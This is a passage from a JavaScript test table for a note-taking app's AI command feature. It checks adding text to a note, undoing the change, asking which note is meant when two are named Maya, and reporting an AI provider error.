    `const p = 'people/Maya.md', was = __S.notes.files[p]; __aiReplies.push(__aiPlan([['add-to-note', { note: 'maya', text: '- call her' }]])); return __aiStart('add call her to maya').then(() => __until(() => __aiStep(0))).then(() => { const s = __aiStep(0); if (s.title !== 'Add to Note' || s.rows.note !== p || s.rows.text !== '- call her') throw new Error(JSON.stringify(s)); __key('Enter'); return __until(() => __toast() === 'added to Maya. Z undo' && __S.notes.files[p] === was + '- call her\\n'); }).then(() => { __key('z'); return __until(() => __toast() === 'undone.' && __S.notes.files[p] === was); }).then(() => { __change(() => __notes.outside.put('Maya.md', 'x')); __aiReplies.push(__aiPlan([['add-to-note', { note: 'Maya', text: 'x' }]])); return __aiStart('add x to maya'); }).then(() => __until(() => __aiText('ai-msg') === 'ai: no plan. step 1: notes named “Maya”: Maya.md, people/Maya.md. say which.')).then(() => { __key('Escape'); __change(() => __notes.outside.drop('Maya.md')); document.activeElement?.blur(); __key('1'); return __until(() => __S.screen === 'list'); })`,
    undefined,
    0,
  ],
  [
    'ai provider error',
    `__B.ai = async (req) => { __ai.push(req); throw new Error('need model. pick one in settings.'); }; return __aiStart('x').then(() => __until(() => __aiText('ai-msg') === 'ai: no plan. need model. pick one in settings.')).then(() => { __key('Escape'); return __until(() => !document.querySelector('.ai')); }).then(() => { delete __B.ai; delete __B.aiStop; __aiOn(false); })`,
    undefined,
    0,
  ],
];
